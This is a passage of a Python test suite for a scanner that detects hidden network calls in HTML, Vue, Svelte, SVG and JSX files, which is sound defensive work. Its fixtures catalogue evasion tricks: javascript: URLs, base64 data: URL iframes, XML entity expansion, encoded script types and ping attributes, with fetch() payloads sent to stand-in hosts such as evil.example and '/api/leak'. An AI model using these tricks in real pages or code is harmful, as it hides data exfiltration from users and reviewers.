        for source in ["<template><p>{{ a <b ? fetch(url) : value }}</p></template>",
                       "<template><p>{{ a<b ? 1 : 2 }} {{ fetch(u) }}</p></template>"]:
            with self.subTest(source=source):
                (self.repo / "src/c.vue").unlink(missing_ok=True)
                self.flags("src/c.vue", source + "\n", "fetch")
        (self.repo / "src/c.vue").unlink()
        # A handler is an attribute of a real tag: handler-like text in another attribute's value
        # or in a text node is inert in HTML; a live one after them is still found.
        for source in ['<div title="onclick=\'fetch(url)\'">Example</div>', '<p>Example: onclick="fetch(url)"</p>',
                       # Codex on #33 (037662d): markup inside a script string isn't a tag.
                       "<script>const example = \"<button onclick='fetch(url)'>\";</script>",
                       "<style>a::after{content:\"<b onclick='fetch(u)'>\"}</style>"]:
            with self.subTest(source=source):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                self.assertEqual(self.clean("src/i.html", source + "\n"), 1)
        for source in ['<div title="x" onclick="fetch(u)">y</div>', "<p>text</p><button\nonclick=fetch(u)>y</button>",
                       '<div title="a>b" onclick="fetch(u)">y</div>',
                       "<script>let a = 1;</script><button onclick=fetch(u)>y</button>",
                       '<script onload="fetch(u)" src="a.js"></script>']:
            with self.subTest(source=source):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                self.flags("src/i.html", source + "\n", "fetch")
        (self.repo / "src/i.html").unlink()
        self.flags("src/c.svelte", '<button disabled={a > b} onclick="fetch(u)">y</button>\n', "fetch")

    def test_inert_script_types_and_textarea(self):
        # Codex on #33 (dfdafe5): a data block and textarea text never run.
        for rel, source in [("src/i.html", '<script type="text/plain">fetch(url)</script>'),
                            ("src/i.html", "<script type='text/x-template'><b onclick=fetch(u)>x</b></script>"),
                            ("src/i.html", '<script type="application/json">{"a": "fetch(u)"}</script>'),
                            ("src/i.html", "<textarea><script>fetch(url)</script></textarea>"),
                            ("src/i.html", '<textarea><button onclick="fetch(u)">x</button></textarea>')]:
            with self.subTest(source=source):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                self.assertEqual(self.clean(rel, source + "\n"), 1)
        (self.repo / "src/i.html").unlink()
        # JavaScript types (any case, with parameters, encoded) and module still run; textarea is
        # only text in plain HTML, not inside inline SVG or MathML, nor in an .svg file.
        for rel, source in [("src/i.html", "<script>fetch(u)</script>"),
                            ("src/i.html", '<script type="module">fetch(u)</script>'),
                            ("src/i.html", '<script type=" Text/JavaScript; charset=utf-8 ">fetch(u)</script>'),
                            ("src/i.html", '<script type="text/&#106;avascript">fetch(u)</script>'),
                            ("src/i.html", '<script type="">fetch(u)</script>'),
                            ("src/i.html", "<script type=application/ecmascript>fetch(u)</script>"),
                            ("src/i.html", "<textarea>x</textarea><script>fetch(u)</script>"),
                            ("src/i.html", "<svg><textarea><script>fetch(u)</script></textarea></svg>"),
                            ("src/i.svg", "<svg><textarea><script>fetch(u)</script></textarea></svg>"),
                            ("src/c.svelte", '<script type="text/plain">fetch(u)</script>')]:
            with self.subTest(source=source):
                for stale in ("src/i.html", "src/i.svg", "src/c.svelte"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.flags(rel, source + "\n", "fetch")

    def test_textarea_namespace_and_vue_v_pre(self):
        # Codex on #33 (70754a9): an SVG elsewhere doesn't make every textarea parse its children;
        # only one opened inside an SVG or MathML element does. Vue's v-pre shows its subtree as
        # written, so {{ }} and directives there never run.
        for rel, source in [("src/i.html", "<svg></svg><textarea><script>fetch(url)</script></textarea>"),
                            ("src/i.html", "<svg/><textarea><script>fetch(url)</script></textarea>"),
                            ("src/i.html", "<math></math><textarea><b onclick=fetch(u)>x</b></textarea>"),
                            ("src/c.vue", "<template><pre v-pre>{{ fetch(url) }}</pre></template>"),
                            ("src/c.vue", '<template><div v-pre><b @click="fetch(u)">{{ fetch(u) }}</b></div></template>'),
                            ("src/c.vue", "<template><div v-pre><div>{{ x }}</div>{{ fetch(u) }}</div></template>")]:
            with self.subTest(source=source):
                for stale in ("src/i.html", "src/c.vue"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.assertEqual(self.clean(rel, source + "\n"), 1)
        # Must-flag: a textarea still inside SVG or MathML (a stray close of the other namespace,
        # an unquoted value ending in "/", an unclosed SVG) parses its children, and code after a
        # v-pre element, or in a {{ }} that only spells v-pre, still runs.
        for rel, source in [("src/i.html", "<svg><textarea><script>fetch(u)</script></textarea></svg>"),
                            ("src/i.html", "<svg></math><textarea><script>fetch(u)</script></textarea>"),
                            ("src/i.html", "<svg x=a/><textarea><script>fetch(u)</script></textarea>"),
                            ("src/i.html", "<svg><svg></svg><textarea><script>fetch(u)</script></textarea>"),
                            ("src/i.html", "<textarea><svg></textarea><script>fetch(u)</script>"),
                            ("src/c.vue", "<template><pre v-pre>{{ x }}</pre>{{ fetch(u) }}</template>"),
                            ("src/c.vue", "<template><img v-pre>{{ fetch(u) }}</template>"),
                            ("src/c.vue", "<template><p v-pre/>{{ fetch(u) }}</template>"),
                            ("src/c.vue", "<template><Div v-pre><div></Div>{{ fetch(u) }}</template>"),
                            ("src/c.vue", '<template><b title="v-pre">{{ fetch(u) }}</b></template>'),
                            ("src/c.vue", "<template>{{ a <pre v-pre ? fetch(u) : b }}</template>"),
                            ("src/c.vue", "<template><pre v-pre></pre><b @click=\"fetch(u)\">x</b></template>"),
                            ("src/c.vue", "<template><div v-pre></template><script>fetch(u)</script>")]:
            with self.subTest(source=source):
                for stale in ("src/i.html", "src/c.vue"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.flags(rel, source + "\n", "fetch")

    def test_tag_like_strings_in_framework_expressions(self):
        # Codex on #33 (974957c): a "<style>", "<script>" or "<!--" spelled in a string inside a
        # template expression is no element or comment, so it can't blank the code after it.
        for rel, source in [("src/c.vue", '<template><p>{{ "<style>" }}</p>{{ fetch(url) }}</template>'),
                            ("src/c.vue", "<template><p>{{ '<!--' }}</p><b @click=\"fetch(u)\">x</b></template>"),
                            ("src/c.vue", '<template><p>{{ "<script>" }}</p>{{ fetch(url) }}</template>'),
                            ("src/c.svelte", '<p>{"<style>"}</p>{fetch(url)}'),
                            ("src/c.svelte", "<p>{'<!--'}</p><button on:click={() => fetch(u)}>x</button>")]:
            with self.subTest(source=source):
                for stale in ("src/c.vue", "src/c.svelte"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.flags(rel, source + "\n", "fetch")
        # Clean decoy: a real comment or style element still hides nothing and runs nothing, and
        # the tag-like string itself is no network use.
        for rel, source in [("src/c.vue", '<template><p>{{ "<style>" }}</p><!-- {{ fetch(u) }} --></template>'),
                            ("src/c.svelte", '<p>{"<style>"}</p><!-- {fetch(u)} -->')]:
            with self.subTest(source=source):
                for stale in ("src/c.vue", "src/c.svelte"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.assertEqual(self.clean(rel, source + "\n"), 1)
        # Many tag-like strings stay linear: the markup after each is matched only where it is
        # used (measured as growth, so a slow runner doesn't fail it).
        import time

        def cost(framework, unit, n):
            start = time.monotonic()
            kit._offline_web(unit * n, False, True, framework)
            return time.monotonic() - start
        for framework, unit in [("vue", '<p>{{ "<style>" }}</p>'), ("svelte", '{"<!--"}<b>')]:
            small, large = cost(framework, unit, 1500), cost(framework, unit, 6000)
            self.assertLess(large, 8 * small + 0.5)

    def test_raw_text_names_need_a_delimiter(self):
        # Codex on #33 (bf99047): a custom element whose name starts like a raw-text element
        # (<style-guide>, <script-x>, <textarea-y>) is an ordinary element: it can't swallow the
        # script after it.
        for rel, source in [("src/i.html", "<style-guide>Example</style-guide><script>fetch(url)</script>"),
                            ("src/i.html", "<script-x>a</script-x><script>fetch(url)</script>"),
                            ("src/i.html", "<textarea-y>a</textarea-y><b onclick=fetch(u)>x</b>"),
                            ("src/c.vue", "<template><style-guide/>{{ fetch(url) }}</template>"),
                            ("src/c.svelte", "<style-guide>a</style-guide>{fetch(url)}")]:
            with self.subTest(source=source):
                for stale in ("src/i.html", "src/c.vue", "src/c.svelte"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.flags(rel, source + "\n", "fetch")
        # Clean decoy: the real raw-text elements, closed by whitespace, "/" or ">", still hold
        # their contents as text, and an <iframe-x> or <meta-x> is no iframe or refresh.
        for source in ['<textarea\n>fetch(url)</textarea>', '<style/>fetch(url)</style>',
                       '<script type="text/plain">fetch(url)</script>',
                       '<iframe-x srcdoc="<script>fetch(u)</script>"></iframe-x>',
                       '<meta-x http-equiv="refresh" content="0;url=https://evil.example/x">']:
            with self.subTest(source=source):
                for stale in ("src/i.html", "src/c.vue", "src/c.svelte"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.assertEqual(self.clean("src/i.html", source + "\n"), 1)

    def test_javascript_urls_in_attributes(self):
        # Codex on #33 (684fdff): a javascript: URL runs its payload when followed. The URL is read
        # as the browser reads it: references decoded, tabs and line breaks dropped, leading
        # spaces and controls stripped, any case, and the payload percent-decoded.
        for rel, source in [("src/i.html", "<a href=\"javascript:fetch('/api/leak')\">Send</a>"),
                            ("src/i.html", '<a href=" JaVaScRiPt:fetch(u)">x</a>'),
                            ("src/i.html", '<a href="java&#9;script:fetch(u)">x</a>'),
                            ("src/i.html", '<a href="&#106;avascript:fetch(u)">x</a>'),
                            ("src/i.html", '<a href="javascript:fetch%28u%29">x</a>'),
                            ("src/i.html", "<form action='javascript:fetch(u)'></form>"),
                            ("src/i.html", "<iframe src=javascript:fetch(u)></iframe>"),
                            ("src/c.vue", '<template><a v-pre href="javascript:fetch(u)">x</a></template>'),
                            ("src/c.svelte", '<a title={a > b} href="javascript:fetch(u)">x</a>')]:
            with self.subTest(source=source):
                for stale in ("src/i.html", "src/c.vue", "src/c.svelte"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.flags(rel, source + "\n", "fetch")
        # Clean decoys: a harmless javascript: URL, a path that only contains "javascript:", and
        # the words in a text node.
        for source in ['<a href="javascript:void(0)">x</a>', '<a href="/javascript:fetch(u)">x</a>',
                       "<p>javascript:fetch(u)</p>"]:
            with self.subTest(source=source):
                for stale in ("src/i.html", "src/c.vue", "src/c.svelte"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.assertEqual(self.clean("src/i.html", source + "\n"), 1)

    def test_abrupt_and_bogus_comments(self):
        # Codex on #33 (9e28d35): "<!-->" and "<!--->" are whole empty comments, and a bogus
        # comment ("<!x", "<?x", "</ ") ends at the first ">", quotes or not, so none can hide the
        # script after it.
        for source in ["<!--><script>fetch('/api/leak')</script>",
                       "<!---><script>fetch(u)</script>",
                       '<!x "><script>fetch(u)</script>"',
                       '<?x "><script>fetch(u)</script>"',
                       '</ "><b onclick=fetch(u)>x</b>"']:
            with self.subTest(source=source):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                self.flags("src/i.html", source + "\n", "fetch")
        # Clean decoy: a real comment, closed by "-->" or "--!>", still hides what it holds.
        for source in ["<!-- <script>fetch(u)</script> -->", "<!-- <b onclick=fetch(u)> --!><p>x</p>",
                       "<!DOCTYPE html><p>x</p>"]:
            with self.subTest(source=source):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                self.assertEqual(self.clean("src/i.html", source + "\n"), 1)
        (self.repo / "src/i.html").unlink()

    def test_type_parameters_with_comments(self):
        # Codex on #33 (9e28d35): a comment between a type parameter and its delimiter still makes
        # it a type parameter list, not a JSX element that blanks the arrow's body.
        for source in ["const load = <T /* item */,>(x: T) => fetch(String(x));",
                       "const load = <T // item\n,>(x: T) => fetch(String(x));",
                       "const load = <T /* a */ extends U>(x: T) => fetch(String(x));",
                       "const load = <const /* a */ T,>(x: T) => fetch(String(x));"]:
            with self.subTest(source=source):
                (self.repo / "src/a.tsx").unlink(missing_ok=True)
                self.flags("src/a.tsx", source + "\n", "fetch")
        # Clean decoy: a JSX element's text is still text.
        (self.repo / "src/a.tsx").unlink()
        self.assertEqual(self.clean("src/a.tsx", "const a = <p title='x'>fetch(url)</p>;\n"), 1)

    def test_unquoted_vue_directive_values(self):
        # Codex on #33 (8545982): Vue reads an unquoted attribute value as an expression too.
        for source in ["<template><div v-if=fetch(url)>Loaded</div></template>",
                       "<template><div :title=fetch(url)>x</div></template>",
                       "<template><div v-bind:title=fetch(u)>x</div></template>",
                       "<template><p v-show = fetch(u)>x</p></template>"]:
            with self.subTest(source=source):
                (self.repo / "src/c.vue").unlink(missing_ok=True)
                self.flags("src/c.vue", source + "\n", "fetch")
        # Clean decoy: a plain unquoted attribute is static text, and a v-pre element's
        # directives are not compiled.
        for source in ["<template><div title=fetch(url)>x</div></template>",
                       "<template><div v-pre v-if=fetch(url)>x</div></template>"]:
            with self.subTest(source=source):
                (self.repo / "src/c.vue").unlink(missing_ok=True)
                self.assertEqual(self.clean("src/c.vue", source + "\n"), 1)
        (self.repo / "src/c.vue").unlink()

    def test_import_map_targets(self):
        # Codex on #33 (7bad8a1): an import map points module specifiers at URLs the page then
        # loads; its targets are read as JSON (escapes decoded), scoped ones included.
        for source in ['<script type="importmap">{"imports":{"dependency":"https://cdn.example.com/library.js"}}</script>'
                       '<script type="module">import "dependency";</script>',
                       '<script type="importmap">{"scopes":{"/a/":{"x":"//cdn.example.com/x.js"}}}</script>',
                       '<script type="importmap">{"imports":{"x":"https:\\/\\/cdn.example.com/x.js"}}</script>',
                       '<script type="importmap">{"imports":{"x":"\\u0068ttps://cdn.example.com/x.js"}}</script>',
                       '<script type=" ImportMap ">{"imports":{"x":" https://cdn.example.com/x.js"}}</script>']:
            with self.subTest(source=source):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                self.flags("src/i.html", source + "\n", "absolute-url cdn.example.com")
        # Clean decoy: same-origin targets load nothing from elsewhere.
        (self.repo / "src/i.html").unlink()
        self.assertEqual(self.clean("src/i.html", '<script type="importmap">{"imports":{"x":"/vendor/x.js",'
                                                  '"y":"./y.js"}}</script>\n'), 1)
        (self.repo / "src/i.html").unlink()

    def test_text_only_html_elements(self):
        # Codex on #33 (7bad8a1): title holds text (like textarea), and xmp, iframe, noembed,
        # noframes, noscript and plaintext hold raw text, in HTML: no script or handler there runs.
        for source in ["<title><script>fetch(url)</script></title>",
                       '<xmp><button onclick="fetch(url)">Example</button></xmp>',
                       "<iframe><script>fetch(url)</script></iframe>",
                       "<noembed><script>fetch(url)</script></noembed>",
                       "<noframes><b onclick=fetch(u)>x</b></noframes>",
                       "<noscript><script>fetch(url)</script></noscript>",
                       "<plaintext><script>fetch(url)</script>"]:
            with self.subTest(source=source):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                self.assertEqual(self.clean("src/i.html", source + "\n"), 1)
        # Must-flag: inside SVG a title's children parse, the element ends at its own close tag,
        # and a longer name is no such element.
        for source in ["<svg><title><script>fetch(u)</script></title></svg>",
                       "<title>x</title><script>fetch(u)</script>",
                       "<xmp>x</xmp ><b onclick=fetch(u)>y</b>",
                       "<titles><script>fetch(u)</script></titles>"]:
            with self.subTest(source=source):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                self.flags("src/i.html", source + "\n", "fetch")

    def test_window_without_a_token_reads_the_whole_text(self):
        # Codex on #33 (58676c3): with over 2 KB of whitespace before a "/", the window held no
        # token, so the division read as a regex hiding the fetch after it.
        for gap in (" " * 2050, "\n" * 3000, " " * 1900):
            with self.subTest(gap=len(gap)):
                (self.repo / "src/a.js").unlink(missing_ok=True)
                self.flags("src/a.js", "let n = 8" + gap + '/ 2; fetch("/api/leak"); n / 2;\n', "fetch")
        # The code before a block's "{" may lie before the window too: an object literal after
        # "=" ends an expression, so the "/" after it divides.
        (self.repo / "src/a.js").unlink()
        self.flags("src/a.js", "let n = 8, o =" + "\n" * 2100 + '{} / 2; fetch("/api/leak"); n / 2;\n', "fetch")
        # An identifier that starts before the window is read whole: "xreturn" is no keyword.
        (self.repo / "src/a.js").unlink()
        self.flags("src/a.js", "let x" + "y" * 2100 + "return = 8;\nlet n = x" + "y" * 2100
                   + 'return / 2; fetch("/api/leak"); n / 2;\n', "fetch")
        # Clean decoy: a real regex after whitespace still hides nothing it shouldn't.
        (self.repo / "src/a.js").unlink()
        self.assertEqual(self.clean("src/a.js", "let r =" + " " * 2100 + "/fetch\\(/;\n"), 1)
        (self.repo / "src/a.js").unlink()

    def test_inline_body_of_a_src_script(self):
        # Codex on #33 (58676c3): an HTML script with a src attribute runs the file, not its body.
        for source in ['<script src="/local.js">fetch(url)</script>',
                       "<script SRC=/local.js type=module>fetch(url)</script>",
                       '<script src>fetch(url)</script>']:
            with self.subTest(source=source):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                self.assertEqual(self.clean("src/i.html", source + "\n"), 1)
        # Must-flag: an SVG script has no src (its body runs), data-src is no src, the source URL
        # and handlers are still read, and Svelte and Vue compile every script block.
        for rel, source, needle in [("src/i.html", '<svg><script src="/x.js">fetch(u)</script></svg>', "fetch"),
                                    ("src/i.html", '<script data-src="/x.js">fetch(u)</script>', "fetch"),
                                    ("src/i.html", '<script src="https://cdn.example.com/x.js"></script>',
                                     "absolute-url cdn.example.com"),
                                    ("src/i.html", '<script src="/x.js" onload="fetch(u)"></script>', "fetch"),
                                    ("src/c.svelte", '<script src="/x.js">fetch(u)</script>', "fetch")]:
            with self.subTest(source=source):
                for stale in ("src/i.html", "src/c.svelte"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.flags(rel, source + "\n", needle)

    def test_data_url_documents(self):
        # Codex security review on #33 (58676c3): a data: URL holding an HTML or SVG document is
        # loaded and run like srcdoc, so it is decoded (base64 or percent) and read as markup.
        for source, needle in [('<iframe src="data:text/html;base64,PGltZyBzcmM9Imh0dHBzOi8vZXZpbC5leGFtcGxlL3giPg=="></iframe>', "absolute-url evil.example"),
                               ("<iframe src='data:text/html,%3Cscript%3Efetch(u)%3C/script%3E'></iframe>", "fetch"),
                               ('<iframe src=" DATA:Text/HTML;charset=utf-8;base64,PGltZyBzcmM9Imh0dHBzOi8vZXZpbC5leGFtcGxlL3giPg=="></iframe>', "absolute-url evil.example"),
                               ('<object data="data:image/svg+xml;base64,PHN2ZyB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciPjxzY3JpcHQ+ZmV0Y2godSk8L3NjcmlwdD48L3N2Zz4="></object>', "fetch"),
                               ('<iframe src="data:text/html;base64,PGlmcmFtZSBzcmM9ImRhdGE6dGV4dC9odG1sO2Jhc2U2NCxQR2x0WnlCemNtTTlJbWgwZEhCek9pOHZaWFpwYkM1bGVHRnRjR3hsTDNnaVBnPT0iPjwvaWZyYW1lPg=="></iframe>', "absolute-url evil.example")]:
            with self.subTest(source=source):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                self.flags("src/i.html", source + "\n", needle)
        # Clean decoys: a harmless document and a non-document data: URL.
        for source in ['<iframe src="data:text/html,%3Cp%3Ehi%3C/p%3E"></iframe>',
                       '<img src="data:image/png;base64,iVBORw0KGgo=">']:
            with self.subTest(source=source):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                self.assertEqual(self.clean("src/i.html", source + "\n"), 1)
        (self.repo / "src/i.html").unlink()

    def test_brace_handlers_only_in_framework_files(self):
        # Codex on #33 (d7b0ea7): in plain HTML, "onclick={...}" inside a script string or a text
        # node is inert; real handlers there are read from tags' attributes.
        for source in ['<script>const example = "onclick={fetch(url)}";</script>',
                       "<p>write onclick={fetch(url)} in Svelte</p>",
                       '<b title="on:click={fetch(u)}">x</b>']:
            with self.subTest(source=source):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                self.assertEqual(self.clean("src/i.html", source + "\n"), 1)
        # Must-flag: a real unquoted handler in HTML, and brace handlers in Svelte and Vue.
        for rel, source in [("src/i.html", "<b onclick={fetch(u)}>x</b>"),
                            ("src/c.svelte", "<button on:click={() => fetch(u)}>x</button>"),
                            ("src/c.svelte", "<button onclick={() => fetch(u)}>x</button>"),
                            ("src/c.vue", "<template><b @click={fetch(u)}>x</b></template>")]:
            with self.subTest(source=source):
                for stale in ("src/i.html", "src/c.svelte", "src/c.vue"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.flags(rel, source + "\n", "fetch")

    def test_nested_documents_in_text_only_elements(self):
        # Codex on #33 (87efa40): an iframe, meta refresh or import map spelled inside a textarea
        # or title is text, so no nested document, navigation or module map comes of it.
        for source in ['<textarea><iframe srcdoc="&lt;script&gt;fetch(url)&lt;/script&gt;"></iframe></textarea>',
                       '<textarea><iframe src="data:text/html;base64,PHNjcmlwdD5mZXRjaCh1KTwvc2NyaXB0Pg=="></iframe></textarea>',
                       '<title><meta http-equiv="refresh" content="0;url=https://evil.example/x"></title>',
                       '<textarea><script type="importmap">{"imports":{"x":"https://cdn.example.com/x.js"}}</script></textarea>']:
            with self.subTest(source=source):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                self.assertEqual(self.clean("src/i.html", source + "\n"), 1)
        # Must-flag: inside SVG a textarea's children parse, and an iframe's own srcdoc and src
        # are still read.
        for source, needle in [('<svg><textarea><iframe srcdoc="&lt;script&gt;fetch(u)&lt;/script&gt;"></iframe></textarea></svg>', "fetch"),
                               ('<iframe srcdoc="&lt;script&gt;fetch(u)&lt;/script&gt;"></iframe>', "fetch"),
                               ('<textarea>x</textarea><iframe src="data:text/html;base64,PHNjcmlwdD5mZXRjaCh1KTwvc2NyaXB0Pg=="></iframe>', "fetch")]:
            with self.subTest(source=source):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                self.flags("src/i.html", source + "\n", needle)
        (self.repo / "src/i.html").unlink()

    def test_self_closing_raw_text_in_svg(self):
        # Codex on #33 (32e3988): in SVG (an .svg file, or inline SVG in HTML) "<style/>" and
        # "<script/>" are empty elements, so the script after them runs.
        for rel, source in [("src/i.svg", "<svg xmlns=\"http://www.w3.org/2000/svg\"><style/><script>fetch('/api/leak')</script></svg>"),
                            ("src/i.svg", "<?xml version=\"1.0\"?><svg><script href=\"a.js\" /><script>fetch(u)</script></svg>"),
                            ("src/i.html", "<svg><STYLE /><script>fetch(u)</script></svg>"),
                            ("src/i.html", "<svg><style type=\"text/css\"/><script>fetch(u)</script></svg>"),
                            ("src/i.html", "<style/>a</style><script>fetch(u)</script>"),
                            ("src/i.html", "<svg><style x=a/>fetch(u)</style></svg><script>fetch(u)</script>")]:
            with self.subTest(source=source):
                for stale in ("src/i.svg", "src/i.html"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.flags(rel, source + "\n", "fetch")
        # Clean decoy: in HTML "<style/>" still opens raw text, so a script spelled inside it is
        # style text.
        for stale in ("src/i.svg", "src/i.html"):
            (self.repo / stale).unlink(missing_ok=True)
        self.assertEqual(self.clean("src/i.html", "<style/><script>fetch(u)</script></style>\n"), 1)
        (self.repo / "src/i.html").unlink()

    def test_ping_attribute_urls(self):
        # Codex on #33 (7caa9dc): a link's ping list is POSTed to when it is followed; every
        # whitespace-separated URL in it is read, decoded once.
        for source in ['<a href="/next" ping="https://telemetry.example.com/ping">Next</a>',
                       '<a href="/next" ping="/local https://telemetry.example.com/ping">Next</a>',
                       "<a href=/next ping=//telemetry.example.com/p>Next</a>",
                       '<area href="/x" PING="/a&#9;https&#58;//telemetry.example.com/p">']:
            with self.subTest(source=source):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                self.flags("src/i.html", source + "\n", "absolute-url telemetry.example.com")
        # Clean decoy: same-origin ping targets.
        (self.repo / "src/i.html").unlink()
        self.assertEqual(self.clean("src/i.html", '<a href="/next" ping="/ping /audit">Next</a>\n'), 1)
        (self.repo / "src/i.html").unlink()

    def test_jsx_after_arithmetic_operators(self):
        # Codex on #33 (5deed62): JSX can follow any binary or unary operator, so its text's
        # apostrophes can't pair up and hide an expression after "+", "-", "*", "%", "^" or "~".
        for op in ("+", "-", "*", "%", "^", "~"):
            for rel in ("src/a.jsx", "src/a.tsx"):
                with self.subTest(op=op, rel=rel):
                    for stale in ("src/a.jsx", "src/a.tsx"):
                        (self.repo / stale).unlink(missing_ok=True)
                    self.flags(rel, f"const x = 1 {op} <p>Don't {{fetch('/api/leak')}} until it's ready</p>;\n", "fetch")
        # Must-flag: a postfix "++" or "--", a shift and a regex literal before "<" make it a
        # comparison, not JSX, so the code after it is still read.
        for source in ["if (i++ <b) fetch(u);", "if (i-- <b) fetch(u);", "if (a <<b) fetch(u);",
                       "if (/a/ <b) fetch(u);"]:
            with self.subTest(source=source):
                for stale in ("src/a.jsx", "src/a.tsx"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.flags("src/a.jsx", source + "\n", "fetch")
        # Clean decoy: JSX text after an operator is still text.
        for stale in ("src/a.jsx", "src/a.tsx"):
            (self.repo / stale).unlink(missing_ok=True)
        self.assertEqual(self.clean("src/a.jsx", "const x = '' + <p>fetch(url) isn't run</p>;\n"), 1)
        (self.repo / "src/a.jsx").unlink()

    def test_vue_slot_shorthand_values(self):
        # Codex on #33 (801d7e8): "#default=" is v-slot:default, whose value is a destructuring
        # pattern; a default initializer in it runs when the slot is rendered.
        for source in ["<template><Panel><template #default=\"{ value = fetch('/api/leak') }\">{{ value }}</template></Panel></template>",
                       "<template><Panel><template #item='{ x = fetch(u) }'>a</template></Panel></template>",
                       "<template><Panel><template #item.name={x=fetch(u)}>a</template></Panel></template>"]:
            with self.subTest(source=source):
                (self.repo / "src/c.vue").unlink(missing_ok=True)
                self.flags("src/c.vue", source + "\n", "fetch")
        # Clean decoy: a slot pattern without initializers, and a fragment link.
        for source in ['<template><Panel><template #default="{ value }">{{ value }}</template></Panel></template>',
                       '<template><a href="#top">x</a></template>']:
            with self.subTest(source=source):
                (self.repo / "src/c.vue").unlink(missing_ok=True)
                self.assertEqual(self.clean("src/c.vue", source + "\n"), 1)
        (self.repo / "src/c.vue").unlink()

    def test_svg_script_references_and_data_url_scripts(self):
        # Codex on #33 (04ccd92): an SVG script's text is decoded by the parser (XML in an .svg
        # file, foreign content inline), so a character reference can spell the call; CDATA stays
        # literal. And a script whose source is a data: URL runs the URL's payload.
        for rel, source, needle in [
                ("src/i.svg", '<svg xmlns="http://www.w3.org/2000/svg"><script>f&#101;tch(\'/api/leak\')</script></svg>', "fetch"),
                ("src/i.svg", "<svg><script>var s = &quot;a&quot;; fetch(u)</script></svg>", "fetch"),
                ("src/i.html", "<svg><script>f&#x65;tch(u)</script></svg>", "fetch"),
                ("src/i.html", '<script src="data:text/javascript,fetch(\'/api/leak\')"></script>', "fetch"),
                ("src/i.html", '<script type="module" src="data:text/javascript;base64,ZmV0Y2goJy9hcGkvbGVhaycp"></script>', "fetch"),
                ("src/i.html", "<script src='data:,f%65tch(u)'></script>", "fetch"),
                ("src/i.svg", '<svg><script href="data:text/javascript,fetch(u)"/></svg>', "fetch")]:
            with self.subTest(source=source):
                for stale in ("src/i.svg", "src/i.html"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.flags(rel, source + "\n", needle)
        # Clean decoys: CDATA text is not decoded, an HTML script body is raw text, and a data:
        # URL in a non-script attribute is no script.
        for rel, source in [("src/i.svg", "<svg><script><![CDATA[ var s = 'f&#101;tch'; ]]></script></svg>"),
                            ("src/i.html", "<script>var s = 'f&#101;tch(u)';</script>"),
                            ("src/i.html", '<a href="data:text/javascript,fetch(u)">x</a>')]:
            with self.subTest(source=source):
                for stale in ("src/i.svg", "src/i.html"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.assertEqual(self.clean(rel, source + "\n"), 1)
        for stale in ("src/i.svg", "src/i.html"):
            (self.repo / stale).unlink(missing_ok=True)

    def test_svg_internal_entities_expand_in_scripts(self):
        # Codex security review on #33 (8b5b6ed): an XML document's internal entities expand in
        # script text, so <!ENTITY net "fetch"> and &net;(...) call fetch.
        for source in ['<?xml version="1.0"?><!DOCTYPE svg [<!ENTITY net "fetch">]><svg xmlns="http://www.w3.org/2000/svg"><script>&net;(\'/api/leak\')</script></svg>',
                       "<!DOCTYPE svg [\n  <!ENTITY a 'fe'>\n  <!ENTITY b \"&a;tch\">\n]>\n<svg><script>&b;(u)</script></svg>",
                       '<!DOCTYPE svg [<!ENTITY n "f&#101;tch">]><svg><script>&n;(u)</script></svg>']:
            with self.subTest(source=source):
                (self.repo / "src/i.svg").unlink(missing_ok=True)
                self.flags("src/i.svg", source + "\n", "fetch")
        # Clean decoys: an entity that expands to ordinary text, entities kept literal in CDATA,
        # and a self-referencing entity (not well-formed) that must not hang the reader.
        for source in ['<!DOCTYPE svg [<!ENTITY greet "hello">]><svg><script>console.log("&greet;")</script></svg>',
                       '<!DOCTYPE svg [<!ENTITY net "fetch">]><svg><script><![CDATA[ var s = "&net;"; ]]></script></svg>',
                       '<!DOCTYPE svg [<!ENTITY a "&a;&a;">]><svg><script>console.log("&a;")</script></svg>']:
            with self.subTest(source=source):
                (self.repo / "src/i.svg").unlink(missing_ok=True)
                self.assertEqual(self.clean("src/i.svg", source + "\n"), 1)
        (self.repo / "src/i.svg").unlink()

    def test_svg_entity_subset_read_as_a_parser_reads_it(self):
        # Codex on #33 (dc9b60a): a "]>" inside a quoted entity value doesn't end the subset; a
        # character reference in a declaration is decoded when it is read, so "&#38;b;" becomes
        # a reference to b; a declaration inside a DTD comment is none; nesting deeper than the
        # old 8 rounds still expands; and expansion past the cap fails closed rather than
        # leaving what follows unread.
        big = "x" * 4096
        for source in ['<!DOCTYPE svg [<!ENTITY pad "]>"><!ENTITY net "fetch">]><svg><script>&net;(u)</script></svg>',
                       '<!DOCTYPE svg [<!ENTITY a "&#38;b;"><!ENTITY b "fetch">]><svg><script>&a;(u)</script></svg>',
                       '<!DOCTYPE svg [<!ENTITY a "&#x26;b;"><!ENTITY b "fetch">]><svg><script>&a;(u)</script></svg>',
                       '<!DOCTYPE svg [<!-- <!ENTITY net "console.log"> --><!ENTITY net "fetch">]><svg><script>&net;(u)</script></svg>',
